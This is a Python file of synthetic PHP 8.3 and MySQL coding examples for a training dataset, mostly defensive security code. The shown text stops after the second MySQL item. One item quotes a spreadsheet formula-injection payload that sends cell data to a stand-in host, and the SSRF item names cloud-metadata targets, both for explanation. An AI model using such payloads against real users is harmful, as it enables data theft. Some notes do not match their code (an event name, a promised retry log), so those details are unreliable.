"""30 Distinct Master-Class PHP 8.3 & MySQL 8.0/8.4 Backend & SQL Mastery Examples (15 PHP + 15 MySQL)."""

from __future__ import annotations

from builder.schema import CodingExample

# (id, domain, task_type, subtopics, eval_split, prompt, thinking, answer)
_SPECS: list[tuple[str, str, str, list[str], bool, str, str, str]] = [
    # ==================== 15 PHP 8.3 EXAMPLES ====================
    (
        "php-exp-001",
        "PHP",
        "security_audit",
        ["PHP-8.3", "webhooks", "HMAC-SHA256", "replay-protection"],
        False,
        "Write a production PHP 8.3 webhook signature verifier (`verifyWebhookSignature`) validating HMAC-SHA256 via `hash_equals()` over `timestamp.rawBody` and rejecting replayed webhooks outside a ±300-second window.",
        r"""1. Webhook Verification Traps:
- Always hash the **exact raw request bytes** (`file_get_contents('php://input')`), NEVER re-encoded `json_encode($_POST)`!
- Validate timestamp freshness (`abs($now - $ts) <= $toleranceSec`) BEFORE or alongside `hash_equals()` so captured valid signatures cannot be replayed hours later!
- Use `hash_equals($expected, $provided)` (strict lowercase hex) to prevent timing side-channels!""",
        r"""```php
<?php

declare(strict_types=1);

final readonly class WebhookVerifier
{
    public function __construct(
        private string $secret,
        private int $toleranceSeconds = 300,
    ) {
        if (strlen($secret) < 32) {
            throw new InvalidArgumentException('Webhook secret must be at least 32 bytes.');
        }
    }

    public function verify(string $rawBody, string $timestampHeader, string $signatureHex, ?int $now = null): bool
    {
        if (!ctype_digit($timestampHeader) || !preg_match('/^[a-f0-9]{64}$/i', $signatureHex)) {
            return false;
        }
        $ts = (int) $timestampHeader;
        $current = $now ?? time();
        if (abs($current - $ts) > $this->toleranceSeconds) {
            return false; // Replay window exceeded
        }

        $expected = hash_hmac('sha256', "{$ts}.{$rawBody}", $this->secret);
        return hash_equals($expected, strtolower($signatureHex));
    }
}
```""",
    ),
    (
        "php-exp-002",
        "PHP",
        "security_audit",
        ["PHP-8.3", "CSV-export", "formula-injection", "streaming"],
        False,
        "Build a constant-memory PHP 8.3 CSV export helper that streams rows to `php://output` AND neutralizes Excel/Sheets CSV Formula Injection (`=`, `+`, `-`, `@`, `\t`, `\r`).",
        r"""1. CSV Formula Injection (DDE / Spreadsheet Attack):
- If a user sets their display name to `=HYPERLINK("https://evil.test/?x="&A1,"Click")`, opening an exported admin CSV in Excel executes the formula!
- Fix: Prefix any string cell starting with `=`, `+`, `-`, `@`, `\t`, or `\r` with a leading single quote `'` (or tab-safe quote), stream rows incrementally via `fputcsv()` + `fflush()` so 500,000 rows use O(1) RAM!""",
        r"""```php
<?php

declare(strict_types=1);

final class SafeCsvExporter
{
    public static function neutralizeFormula(string $cell): string
    {
        if ($cell !== '' && in_array($cell[0], ['=', '+', '-', '@', "\t", "\r"], true)) {
            return "'" . $cell;
        }
        return $cell;
    }

    /** @param iterable<list<scalar|null>> $rows */
    public static function stream($handle, array $headers, iterable $rows): void
    {
        fputcsv($handle, array_map(self::neutralizeFormula(...), $headers), ',', '"', '');
        foreach ($rows as $row) {
            $safe = array_map(
                static fn ($v): string => self::neutralizeFormula((string) ($v ?? '')),
                $row
            );
            fputcsv($handle, $safe, ',', '"', '');
        }
        fflush($handle);
    }
}
```

Passing `escape: ''` to `fputcsv()` follows RFC 4180 cleanly and avoids PHP's legacy backslash-escape quirk.""",
    ),
    (
        "php-exp-003",
        "PHP",
        "feature_engineering",
        ["PHP-8.3", "Money", "Value-Object", "readonly", "Enums"],
        False,
        "Implement an immutable PHP 8.3 `Money` value object storing integer minor units (`int $cents`) and a `Currency` Backed Enum with currency-mismatch protection and penny-accurate `allocate(array $ratios)` splitting (no lost cents!).",
        r"""1. Financial Math Rules in PHP:
- NEVER store currency in `float`!
- `add`/`subtract` MUST reject cross-currency operations (`USD + EUR` -> `InvalidArgumentException`).
- Splitting `$1.00` (100 cents) evenly 3 ways (`[1, 1, 1]`) loses 1 cent if you just divide `intdiv(100, 3) == 33` (`33 + 33 + 33 = 99`)! Distribute the `remainder = 100 - sum(shares)` one cent at a time across the first `remainder` buckets (`[34, 33, 33]`), guaranteeing `sum(shares) === original`!""",
        r"""```php
<?php

declare(strict_types=1);

enum Currency: string
{
    case USD = 'USD';
    case EUR = 'EUR';
    case GBP = 'GBP';
}

final readonly class Money
{
    public function __construct(
        public int $cents,
        public Currency $currency,
    ) {}

    public function add(self $other): self
    {
        $this->assertSameCurrency($other);
        return new self($this->cents + $other->cents, $this->currency);
    }

    /**
     * Penny-exact allocation across positive integer ratios (zero lost cents).
     *
     * @param non-empty-list<positive-int> $ratios
     * @return list<self>
     */
    public function allocate(array $ratios): array
    {
        $totalRatio = array_sum($ratios);
        if ($totalRatio <= 0) {
            throw new InvalidArgumentException('Ratios must sum to a positive integer.');
        }

        $remainder = $this->cents;
        $shares = [];
        foreach ($ratios as $ratio) {
            $share = intdiv($this->cents * $ratio, $totalRatio);
            $shares[] = $share;
            $remainder -= $share;
        }

        $step = $remainder >= 0 ? 1 : -1;
        for ($i = 0; $remainder !== 0; $i = ($i + 1) % count($shares)) {
            $shares[$i] += $step;
            $remainder -= $step;
        }

        return array_map(fn (int $c): self => new self($c, $this->currency), $shares);
    }

    private function assertSameCurrency(self $other): void
    {
        if ($this->currency !== $other->currency) {
            throw new InvalidArgumentException("Currency mismatch: {$this->currency->value} vs {$other->currency->value}");
        }
    }
}
```""",
    ),
    (
        "php-exp-004",
        "PHP",
        "security_audit",
        ["PHP-8.3", "password-reset", "crypto", "timing-safe"],
        False,
        "Design a secure Password Reset token generator & verifier in PHP 8.3 that stores ONLY the SHA-256 hash of the token in MySQL, enforces single-use atomic consumption, and expires after 30 minutes.",
        r"""1. Why Storing Plaintext Reset Tokens in MySQL Is Dangerous:
- A read-only SQL leak exposes every active reset token -> full account takeover!
- Instead, email the user a 256-bit `bin2hex(random_bytes(32))` raw token, store `hash('sha256', $rawToken)` in `password_resets(token_hash UNIQUE, user_id, expires_at, used_at)`, and atomically consume via `UPDATE password_resets SET used_at = NOW(6) WHERE token_hash = :h AND used_at IS NULL AND expires_at > NOW(6)` checking `rowCount() === 1`!""",
        r"""```php
<?php

declare(strict_types=1);

final readonly class PasswordResetService
{
    public function __construct(private PDO $pdo) {}

    /** @return string Raw token to send via email (never persisted in plaintext). */
    public function issueToken(int $userId, int $ttlMinutes = 30): string
    {
        $rawToken = bin2hex(random_bytes(32));
        $tokenHash = hash('sha256', $rawToken);

        $stmt = $this->pdo->prepare(
            'INSERT INTO password_resets (user_id, token_hash, expires_at)
             VALUES (:uid, :hash, DATE_ADD(UTC_TIMESTAMP(6), INTERVAL :ttl MINUTE))'
        );
        $stmt->bindValue(':uid', $userId, PDO::PARAM_INT);
        $stmt->bindValue(':hash', $tokenHash, PDO::PARAM_STR);
        $stmt->bindValue(':ttl', max(5, min($ttlMinutes, 60)), PDO::PARAM_INT);
        $stmt->execute();

        return $rawToken;
    }

    /** Atomically marks token used once and returns user_id, or null if invalid/expired/reused. */
    public function consumeToken(string $rawToken): ?int
    {
        if (!preg_match('/^[a-f0-9]{64}$/', $rawToken)) {
            return null;
        }
        $tokenHash = hash('sha256', $rawToken);

        $this->pdo->beginTransaction();
        try {
            $stmt = $this->pdo->prepare(
                'SELECT id, user_id FROM password_resets
                 WHERE token_hash = :hash AND used_at IS NULL AND expires_at > UTC_TIMESTAMP(6)
                 LIMIT 1 FOR UPDATE'
            );
            $stmt->execute([':hash' => $tokenHash]);
            $row = $stmt->fetch(PDO::FETCH_ASSOC);
            if ($row === false) {
                $this->pdo->rollBack();
                return null;
            }

            $upd = $this->pdo->prepare('UPDATE password_resets SET used_at = UTC_TIMESTAMP(6) WHERE id = :id');
            $upd->execute([':id' => (int) $row['id']]);
            $this->pdo->commit();
            return (int) $row['user_id'];
        } catch (Throwable $e) {
            if ($this->pdo->inTransaction()) {
                $this->pdo->rollBack();
            }
            throw $e;
        }
    }
}
```""",
    ),
    (
        "php-exp-005",
        "PHP",
        "feature_engineering",
        ["PHP-8.3", "middleware", "pipeline", "architecture"],
        False,
        "Implement a clean, typed onion-style HTTP Middleware Pipeline in PHP 8.3 (`MiddlewareInterface` + `Pipeline`) without external framework dependencies.",
        r"""1. Onion Middleware Mechanics:
- Each middleware receives `(Request $req, callable $next): Response`, letting it inspect/short-circuit BEFORE `$next($req)` (e.g., Auth/CSRF/RateLimit) AND modify headers/log latency AFTER `$next($req)`!
- Fold middleware array in reverse (`array_reverse`) around the core handler so execution runs in exact registration order `[M1 -> M2 -> Handler -> M2 -> M1]`!""",
        r"""```php
<?php

declare(strict_types=1);

interface MiddlewareInterface
{
    /** @param callable(array<string, mixed>): array<string, mixed> $next */
    public function process(array $request, callable $next): array;
}

final readonly class MiddlewarePipeline
{
    /** @param list<MiddlewareInterface> $middlewares */
    public function __construct(private array $middlewares) {}

    /**
     * @param array<string, mixed> $request
     * @param callable(array<string, mixed>): array<string, mixed> $coreHandler
     * @return array<string, mixed>
     */
    public function handle(array $request, callable $coreHandler): array
    {
        $runner = array_reduce(
            array_reverse($this->middlewares),
            static fn (callable $next, MiddlewareInterface $mw): callable =>
                static fn (array $req): array => $mw->process($req, $next),
            $coreHandler
        );

        return $runner($request);
    }
}
```""",
    ),
    (
        "php-exp-006",
        "PHP",
        "security_audit",
        ["PHP-8.3", "file-download", "path-traversal", "streaming"],
        False,
        "Write a secure PHP 8.3 authenticated file download streamer that blocks path traversal & symlink escapes, sets `Content-Disposition: attachment` safely, disables script timeout, and streams large files in 64KB chunks without `readfile()` memory spikes.",
        r"""1. File Download Security & Memory Traps:
- NEVER concatenate `$_GET['file']` directly into a path! Map database file IDs to safe UUID filenames, AND verify `realpath($candidate)` starts with `$realStorageDir . DIRECTORY_SEPARATOR`!
- Clear any active output buffers (`while (ob_get_level() > 0) ob_end_clean();`) before streaming binary chunks so PHP never buffers a 2GB download into RAM!
- Emit `X-Content-Type-Options: nosniff` and strip unsafe quotes/CR/LF from the download filename!""",
        r"""```php
<?php

declare(strict_types=1);

final readonly class SafeFileDownloader
{
    private string $realBase;

    public function __construct(string $storageDir)
    {
        $real = realpath($storageDir);
        if ($real === false || !is_dir($real)) {
            throw new RuntimeException('Storage directory not found.');
        }
        $this->realBase = $real;
    }

    public function streamDownload(string $storedRelativePath, string $downloadName): void
    {
        $candidate = realpath($this->realBase . DIRECTORY_SEPARATOR . ltrim($storedRelativePath, '/\\'));
        if ($candidate === false || !is_file($candidate) || !str_starts_with($candidate, $this->realBase . DIRECTORY_SEPARATOR)) {
            http_response_code(404);
            exit('File not found.');
        }

        $safeName = preg_replace('/[^A-Za-z0-9._-]/', '_', basename($downloadName)) ?: 'download.bin';
        while (ob_get_level() > 0) {
            ob_end_clean();
        }

        header('Content-Type: application/octet-stream');
        header('X-Content-Type-Options: nosniff');
        header('Content-Disposition: attachment; filename="' . $safeName . '"');
        header('Content-Length: ' . (string) filesize($candidate));
        header('Cache-Control: private, no-store');

        $fh = fopen($candidate, 'rb');
        if ($fh === false) {
            http_response_code(500);
            exit;
        }
        try {
            while (!feof($fh) && connection_status() === CONNECTION_NORMAL) {
                echo fread($fh, 65536);
                flush();
            }
        } finally {
            fclose($fh);
        }
    }
}
```""",
    ),
    (
        "php-exp-007",
        "PHP",
        "feature_engineering",
        ["PHP-8.3", "cursor-pagination", "HMAC", "base64url"],
        False,
        "Implement an opaque, tamper-proof HMAC-signed Keyset Pagination Cursor encoder/decoder in PHP 8.3 so clients cannot forge SQL cursor fields or trigger type errors.",
        r"""1. Why Sign Opaque Pagination Cursors:
- Exposing raw `cursor=12345` invites parameter tampering and couples clients to internal column names!
- Encoding `(created_at, id)` as compact JSON + truncated HMAC-SHA256 tag (verified via `hash_equals`) keeps cursors opaque, URL-safe, and tamper-evident!
- Use URL-safe Base64 (`+/` -> `-_`, strip `=`) so cursors survive query-string encoding cleanly without `%2B` or `%3D` corruption across proxies.""",
        r"""```php
<?php

declare(strict_types=1);

final readonly class SignedCursor
{
    public function __construct(private string $secret)
    {
        if (strlen($secret) < 32) {
            throw new InvalidArgumentException('Cursor secret must be >= 32 bytes.');
        }
    }

    public function encode(string $createdAt, int $id): string
    {
        $payload = json_encode(['t' => $createdAt, 'i' => $id], JSON_THROW_ON_ERROR);
        $b64 = rtrim(strtr(base64_encode($payload), '+/', '-_'), '=');
        $mac = hash_hmac('sha256', $b64, $this->secret);
        return $b64 . '.' . substr($mac, 0, 32);
    }

    /** @return array{createdAt: string, id: int}|null */
    public function decode(string $cursor): ?array
    {
        $parts = explode('.', $cursor, 2);
        if (count($parts) !== 2) {
            return null;
        }
        [$b64, $providedMac] = $parts;
        $expectedMac = substr(hash_hmac('sha256', $b64, $this->secret), 0, 32);
        if (!hash_equals($expectedMac, $providedMac)) {
            return null;
        }

        $json = base64_decode(strtr($b64, '-_', '+/'), true);
        if ($json === false) {
            return null;
        }
        try {
            $data = json_decode($json, true, 8, JSON_THROW_ON_ERROR);
        } catch (JsonException) {
            return null;
        }
        if (!is_array($data) || !is_string($data['t'] ?? null) || !is_int($data['i'] ?? null)) {
            return null;
        }
        return ['createdAt' => $data['t'], 'id' => $data['i']];
    }
}
```""",
    ),
    (
        "php-exp-008",
        "PHP",
        "security_audit",
        ["PHP-8.3", "SSRF", "URL-validation", "private-IP"],
        False,
        "Write an SSRF-safe URL validator in PHP 8.3 that allows only `http`/`https` schemes, resolves DNS, and rejects loopback, link-local (AWS metadata `169.254.169.254`), private RFC1918, and reserved IPv4/IPv6 ranges.",
        r"""1. PHP SSRF Defense Rules:
- `filter_var($url, FILTER_VALIDATE_URL)` alone allows `http://169.254.169.254/latest/meta-data/` and `http://127.0.0.1:6379/`!
- Resolve DNS records (`dns_get_record($host, DNS_A | DNS_AAAA)`) AND test EVERY returned IP with `filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)`!
- Return the exact validated IP so the caller pins it via `CURLOPT_RESOLVE` (eliminating DNS rebinding!).""",
        r"""```php
<?php

declare(strict_types=1);

final class SsrfGuard
{
    /** @return array{url: string, host: string, port: int, pinnedIp: string} */
    public static function validatePublicUrl(string $rawUrl): array
    {
        $parts = parse_url(trim($rawUrl));
        if (!is_array($parts)) {
            throw new InvalidArgumentException('Malformed URL.');
        }

        $scheme = strtolower((string) ($parts['scheme'] ?? ''));
        $host = strtolower((string) ($parts['host'] ?? ''));
        if (!in_array($scheme, ['http', 'https'], true) || $host === '' || isset($parts['user']) || isset($parts['pass'])) {
            throw new InvalidArgumentException('Only credential-free http/https URLs are allowed.');
        }

        $port = (int) ($parts['port'] ?? ($scheme === 'https' ? 443 : 80));
        if ($port < 1 || $port > 65535) {
            throw new InvalidArgumentException('Invalid port.');
        }

        $ips = filter_var($host, FILTER_VALIDATE_IP) ? [$host] : self::resolveIps($host);
        if ($ips === []) {
            throw new RuntimeException('Hostname failed DNS resolution.');
        }

        foreach ($ips as $ip) {
            $ok = filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE);
            if ($ok === false) {
                throw new RuntimeException("Blocked non-public destination IP: {$ip}");
            }
        }

        return ['url' => $rawUrl, 'host' => $host, 'port' => $port, 'pinnedIp' => $ips[0]];
    }

    /** @return list<string> */
    private static function resolveIps(string $host): array
    {
        $records = @dns_get_record($host, DNS_A | DNS_AAAA);
        if (!is_array($records)) {
            return [];
        }
        $ips = [];
        foreach ($records as $rec) {
            if (isset($rec['ip']) && is_string($rec['ip'])) {
                $ips[] = $rec['ip'];
            } elseif (isset($rec['ipv6']) && is_string($rec['ipv6'])) {
                $ips[] = $rec['ipv6'];
            }
        }
        return $ips;
    }
}
```""",
    ),
    (
        "php-exp-009",
        "PHP",
        "feature_engineering",
        ["PHP-8.3", "idempotency", "MySQL", "payments"],
        False,
        "Implement an HTTP `Idempotency-Key` store in PHP 8.3 + MySQL 8 so retried payment `POST` requests return the exact cached response and reject conflicting payloads reusing the same key (`409 Conflict`).",
        r"""1. Idempotency-Key Edge Cases:
- Store `request_hash = hash('sha256', $rawBody)` alongside `idempotency_key` + `user_id` (`UNIQUE(user_id, idempotency_key)`).
- If a duplicate key arrives with a DIFFERENT `request_hash` -> return `409 Conflict` (client bug reusing key for a different order!).
- Use `INSERT IGNORE` (or duplicate-key catch) so two simultaneous retries never execute the payment side effect twice!""",
        r"""```php
<?php

declare(strict_types=1);

final readonly class IdempotencyStore
{
    public function __construct(private PDO $pdo) {}

    /**
     * @return array{state: 'acquired'|'replay'|'conflict'|'in_progress', status?: int, body?: string}
     */
    public function begin(int $userId, string $key, string $requestHash): array
    {
        $ins = $this->pdo->prepare(
            'INSERT IGNORE INTO idempotency_keys (user_id, idempotency_key, request_hash, status_code, response_body)
             VALUES (:uid, :k, :h, NULL, NULL)'
        );
        $ins->execute([':uid' => $userId, ':k' => $key, ':h' => $requestHash]);

        if ($ins->rowCount() === 1) {
            return ['state' => 'acquired'];
        }

        $sel = $this->pdo->prepare(
            'SELECT request_hash, status_code, response_body FROM idempotency_keys
             WHERE user_id = :uid AND idempotency_key = :k LIMIT 1'
        );
        $sel->execute([':uid' => $userId, ':k' => $key]);
        $row = $sel->fetch(PDO::FETCH_ASSOC);

        if ($row === false) {
            return ['state' => 'in_progress'];
        }
        if (!hash_equals((string) $row['request_hash'], $requestHash)) {
            return ['state' => 'conflict'];
        }
        if ($row['status_code'] === null) {
            return ['state' => 'in_progress'];
        }
        return [
            'state'  => 'replay',
            'status' => (int) $row['status_code'],
            'body'   => (string) $row['response_body'],
        ];
    }

    public function complete(int $userId, string $key, int $statusCode, string $responseBody): void
    {
        $upd = $this->pdo->prepare(
            'UPDATE idempotency_keys SET status_code = :s, response_body = :b
             WHERE user_id = :uid AND idempotency_key = :k'
        );
        $upd->execute([':s' => $statusCode, ':b' => $responseBody, ':uid' => $userId, ':k' => $key]);
    }
}
```""",
    ),
    (
        "php-exp-010",
        "PHP",
        "feature_engineering",
        ["PHP-8.3", "retry", "backoff", "jitter", "resilience"],
        False,
        "Write a reusable PHP 8.3 retry helper `retryWithJitter(callable $fn, ...)` with exponential backoff, full jitter, and a `$shouldRetry` predicate so non-retryable 4xx errors fail immediately.",
        r"""1. Retry Engineering Rules:
- NEVER retry 4xx validation/auth errors (`$shouldRetry` returns `false` -> rethrow immediately!).
- Use `random_int(0, $capMs)` for full jitter (defeats synchronized retry storms) and `usleep($delayMs * 1000)`!
- Clamp exponential shift (`min($attempt, 10)`) to avoid integer overflow on high retry counts!
- Always log the attempt number and backoff delay on retries, and preserve the original `$e` stack trace when `maxAttempts` is exhausted.""",
        r"""```php
<?php

declare(strict_types=1);

/**
 * @template T
 * @param callable(): T $operation
 * @param callable(Throwable): bool $shouldRetry
 * @return T
 */
function retryWithJitter(
    callable $operation,
    callable $shouldRetry,
    int $maxAttempts = 4,
    int $baseDelayMs = 100,
    int $maxDelayMs = 5000,
): mixed {
    $attempts = max(1, $maxAttempts);

    for ($attempt = 1; $attempt <= $attempts; $attempt++) {
        try {
            return $operation();
        } catch (Throwable $e) {
            if ($attempt === $attempts || !$shouldRetry($e)) {
                throw $e;
            }
            $expCap = min($maxDelayMs, $baseDelayMs * (1 << min($attempt - 1, 10)));
            $sleepMs = random_int(0, max(1, $expCap));
            usleep($sleepMs * 1000);
        }
    }

    throw new LogicException('Unreachable retry state.');
}
```""",
    ),
    (
        "php-exp-011",
        "PHP",
        "feature_engineering",
        ["PHP-8.3", "outbox-pattern", "MySQL", "transactions"],
        False,
        "Implement the Transactional Outbox Pattern in PHP 8.3 + MySQL 8 so creating an order and scheduling its `order.created` event commit atomically in ONE database transaction (zero dual-write message loss).",
        r"""1. Why Dual-Writes Fail:
- Committing MySQL and THEN publishing to RabbitMQ/Kafka loses events if the PHP worker crashes between the two calls!
- Writing the domain row AND the `outbox_events` row inside the **exact same InnoDB transaction** guarantees at-least-once delivery by a background relay worker using `FOR UPDATE SKIP LOCKED`!
- Add an index on `(published_at, id)` in `outbox_events` so the relay worker fetches unpublished rows via index range scan and deletes or archives published events periodically.""",
        r"""```php
<?php

declare(strict_types=1);

final readonly class OrderOutboxService
{
    public function __construct(private PDO $pdo) {}

    public function createOrderWithEvent(int $userId, int $totalCents): int
    {
        $this->pdo->beginTransaction();
        try {
            $ord = $this->pdo->prepare(
                'INSERT INTO orders (user_id, total_cents, status) VALUES (:uid, :total, :status)'
            );
            $ord->execute([':uid' => $userId, ':total' => $totalCents, ':status' => 'confirmed']);
            $orderId = (int) $this->pdo->lastInsertId();

            $evt = $this->pdo->prepare(
                'INSERT INTO outbox_events (aggregate_type, aggregate_id, event_type, payload)
                 VALUES (:atype, :aid, :etype, :payload)'
            );
            $evt->execute([
                ':atype'   => 'order',
                ':aid'     => $orderId,
                ':etype'   => 'order.confirmed',
                ':payload' => json_encode(['orderId' => $orderId, 'userId' => $userId, 'totalCents' => $totalCents], JSON_THROW_ON_ERROR),
            ]);

            $this->pdo->commit();
            return $orderId;
        } catch (Throwable $e) {
            if ($this->pdo->inTransaction()) {
                $this->pdo->rollBack();
            }
            throw $e;
        }
    }
}
```""",
    ),
    (
        "php-exp-012",
        "PHP",
        "feature_engineering",
        ["PHP-8.3", "DTO", "validation", "strict-types"],
        False,
        "Build a strict PHP 8.3 Request DTO factory (`CreateProductDto::fromArray(array $input)`) that rejects wrong types, strips unknown fields, enforces integer-cent bounds, and collects ALL validation errors at once.",
        r"""1. Strict PHP 8.3 Input Hydration:
- Never trust `$_POST`/decoded JSON blindly (`is_string`, `is_int`, trim, `mb_strlen` UTF-8 character count!).
- Return structured field-error map (`array<string, string>`) via a typed `ValidationException` so APIs return clean HTTP `422` JSON responses!
- Rejecting non-integer `priceCents` (e.g., floats or strings) catches precision bugs at the HTTP boundary before anything touches payment or database layers.""",
        r"""```php
<?php

declare(strict_types=1);

final class ValidationException extends RuntimeException
{
    /** @param array<string, string> $errors */
    public function __construct(public readonly array $errors)
    {
        parent::__construct('Validation failed.');
    }
}

final readonly class CreateProductDto
{
    public function __construct(
        public string $sku,
        public string $name,
        public int $priceCents,
    ) {}

    /** @param array<string, mixed> $input */
    public static function fromArray(array $input): self
    {
        $errors = [];

        $sku = is_string($input['sku'] ?? null) ? strtoupper(trim($input['sku'])) : '';
        if (!preg_match('/^[A-Z0-9-]{3,32}$/', $sku)) {
            $errors['sku'] = 'SKU must be 3–32 alphanumeric/hyphen characters.';
        }

        $name = is_string($input['name'] ?? null) ? trim($input['name']) : '';
        $nameLen = mb_strlen($name, 'UTF-8');
        if ($nameLen < 2 || $nameLen > 120) {
            $errors['name'] = 'Name must be 2–120 characters.';
        }

        $price = $input['priceCents'] ?? null;
        if (!is_int($price) || $price < 1 || $price > 100_000_000) {
            $errors['priceCents'] = 'priceCents must be an integer between 1 and 100000000.';
        }

        if ($errors !== []) {
            throw new ValidationException($errors);
        }

        return new self($sku, $name, (int) $price);
    }
}
```""",
    ),
    (
        "php-exp-013",
        "PHP",
        "feature_engineering",
        ["PHP-8.3", "rate-limiter", "MySQL", "fixed-window-atomic"],
        False,
        "Implement an atomic MySQL-backed API Rate Limiter in PHP 8.3 using `INSERT ... ON DUPLICATE KEY UPDATE` so concurrent PHP-FPM workers never suffer check-then-increment race conditions.",
        r"""1. Atomic Counter in Multi-Worker PHP-FPM:
- Running `SELECT count` then `UPDATE count = count + 1` in separate queries under 50 PHP-FPM workers lets bursts bypass the limit!
- Key `(bucket_key, window_start)` as `PRIMARY KEY` and increment atomically in ONE SQL statement, then read the updated count (or use `LAST_INSERT_ID(hits + 1)` trick in MySQL so `lastInsertId()` returns the exact post-increment hit count with ZERO second `SELECT`!).""",
        r"""```php
<?php

declare(strict_types=1);

final readonly class MysqlRateLimiter
{
    public function __construct(private PDO $pdo) {}

    public function allow(string $clientKey, int $limit, int $windowSec = 60): bool
    {
        $windowStart = intdiv(time(), $windowSec) * $windowSec;

        $stmt = $this->pdo->prepare(
            'INSERT INTO rate_limits (bucket_key, window_start, hits)
             VALUES (:k, :w, LAST_INSERT_ID(1))
             ON DUPLICATE KEY UPDATE hits = LAST_INSERT_ID(hits + 1)'
        );
        $stmt->execute([':k' => $clientKey, ':w' => $windowStart]);

        $currentHits = (int) $this->pdo->lastInsertId();
        return $currentHits <= $limit;
    }
}
```""",
    ),
    (
        "php-exp-014",
        "PHP",
        "security_audit",
        ["PHP-8.3", "multi-tenant", "IDOR", "repository"],
        False,
        "Prevent cross-tenant IDOR leaks in a multi-tenant PHP 8.3 SaaS backend by encapsulating a mandatory `TenantScope` value object enforced inside every PDO repository query.",
        r"""1. Structural IDOR Defense:
- Passing raw `int $invoiceId` to `findById($id)` makes it trivially easy for a developer to forget `AND tenant_id = :tid`!
- Requiring a non-nullable `TenantContext $tenant` parameter on EVERY repository method and scoping `WHERE id = :id AND tenant_id = :tid` makes cross-tenant leaks structurally hard to introduce!
- Pair this repository pattern with composite indexes starting with `tenant_id` (e.g., `(tenant_id, id)`) so every tenant-scoped query is both secure and index-optimal.""",
        r"""```php
<?php

declare(strict_types=1);

final readonly class TenantContext
{
    public function __construct(
        public int $tenantId,
        public int $actorUserId,
    ) {
        if ($tenantId <= 0 || $actorUserId <= 0) {
            throw new InvalidArgumentException('Invalid tenant context.');
        }
    }
}

final readonly class TenantInvoiceRepository
{
    public function __construct(private PDO $pdo) {}

    /** @return array<string, mixed>|null */
    public function findOwned(TenantContext $ctx, int $invoiceId): ?array
    {
        $stmt = $this->pdo->prepare(
            'SELECT id, number, total_cents, status
             FROM invoices
             WHERE id = :id AND tenant_id = :tid
             LIMIT 1'
        );
        $stmt->execute([':id' => $invoiceId, ':tid' => $ctx->tenantId]);
        $row = $stmt->fetch(PDO::FETCH_ASSOC);
        return $row === false ? null : $row;
    }
}
```""",
    ),
    (
        "php-exp-015",
        "PHP",
        "architecture",
        ["PHP-8.3", "CLI-worker", "pcntl", "SIGTERM", "graceful-shutdown"],
        True,
        "Build a clean PHP 8.3 long-running CLI queue worker loop that handles `SIGTERM`/`SIGINT` via `pcntl_async_signals(true)`, finishes the current job cleanly before exiting, and recycles itself after `maxJobs` or `maxMemoryBytes` to prevent leaks.",
        r"""1. Long-Running PHP CLI Worker Rules:
- Enable `pcntl_async_signals(true)` so `SIGTERM` from Kubernetes/Supervisor flips `$shouldStop = true` without interrupting mid-job DB transactions!
- Cap both `$processed >= $maxJobs` and `memory_get_usage(true) >= $maxMemoryBytes` so Supervisor cleanly restarts a fresh process before memory fragments!
- Reconnect PDO cleanly if MySQL returns `2006 MySQL server has gone away` between idle poll cycles, and check `connection_status()` or process RSS before claiming new work.""",
        r"""```php
<?php

declare(strict_types=1);

final class GracefulWorker
{
    private bool $stopping = false;

    public function run(
        callable $processOneJob,
        int $maxJobs = 1000,
        int $maxMemoryBytes = 134_217_728,
        int $idleSleepUs = 250_000,
    ): int {
        if (function_exists('pcntl_async_signals')) {
            pcntl_async_signals(true);
            $stop = function (): void { $this->stopping = true; };
            pcntl_signal(SIGTERM, $stop);
            pcntl_signal(SIGINT, $stop);
        }

        $processed = 0;
        while (!$this->stopping && $processed < $maxJobs && memory_get_usage(true) < $maxMemoryBytes) {
            $didWork = (bool) $processOneJob();
            if ($didWork) {
                $processed++;
            } else {
                usleep($idleSleepUs);
            }
        }
        return $processed;
    }
}
```""",
    ),
    # ==================== 15 MYSQL 8.0 / 8.4 EXAMPLES ====================
    (
        "sql-exp-001",
        "MySQL",
        "feature_engineering",
        ["MySQL-8", "window-functions", "ROW_NUMBER", "top-N-per-group"],
        False,
        "Write a MySQL 8 query returning the top 3 highest-value orders per customer (`customer_id`, `order_id`, `total_cents`, `created_at`) with deterministic tie-breaking by `created_at DESC, id DESC`.",
        r"""1. Top-N Per Group Best Practice in MySQL 8:
- Avoid correlated `COUNT(*)` subqueries (`O(N^2)`)!
- Use a CTE with `ROW_NUMBER() OVER (PARTITION BY customer_id ORDER BY total_cents DESC, created_at DESC, id DESC) AS rn` and filter `WHERE rn <= 3` in the outer query!
- Indexing `(customer_id, total_cents DESC, created_at DESC, id DESC)` eliminates the filesort completely!""",
        r"""```sql
WITH ranked_orders AS (
  SELECT
    id AS order_id,
    customer_id,
    total_cents,
    created_at,
    ROW_NUMBER() OVER (
      PARTITION BY customer_id
      ORDER BY total_cents DESC, created_at DESC, id DESC
    ) AS rn
  FROM orders
  WHERE status = 'paid'
)
SELECT customer_id, order_id, total_cents, created_at
FROM ranked_orders
WHERE rn <= 3
ORDER BY customer_id ASC, rn ASC;
```""",
    ),
    (
        "sql-exp-002",
        "MySQL",
        "feature_engineering",
        ["MySQL-8", "window-functions", "moving-average", "RANGE-INTERVAL"],
        False,
        "Calculate daily revenue AND a true calendar 7-day rolling average (not 7-row average—days with zero sales must not stretch the window back 20 days!) in MySQL 8.",
        r"""1. Critical `ROWS` vs `RANGE` Window Trap:
- `ROWS BETWEEN 6 PRECEDING AND CURRENT ROW` counts 7 *rows*, so if a store was closed for 5 days, it averages across 12 calendar days!
- In MySQL 8, **`RANGE BETWEEN INTERVAL 6 DAY PRECEDING AND CURRENT ROW`** over a `DATE` `ORDER BY` computes a true calendar 7-day window!
- Note: if you want zero-sale days counted in the denominator (`SUM / 7`), divide the 7-day `SUM(...)` by `7.0` (rather than `AVG(...)`, which divides only by days present!).""",
        r"""```sql
WITH daily_sales AS (
  SELECT
    DATE(created_at) AS sale_day,
    SUM(total_cents) AS day_cents
  FROM orders
  WHERE status = 'paid'
  GROUP BY DATE(created_at)
)
SELECT
  sale_day,
  day_cents,
  ROUND(
    SUM(day_cents) OVER (
      ORDER BY sale_day
      RANGE BETWEEN INTERVAL 6 DAY PRECEDING AND CURRENT ROW
    ) / 7.0,
    2
  ) AS rolling_7d_avg_cents
FROM daily_sales
ORDER BY sale_day ASC;
```""",
    ),
    (
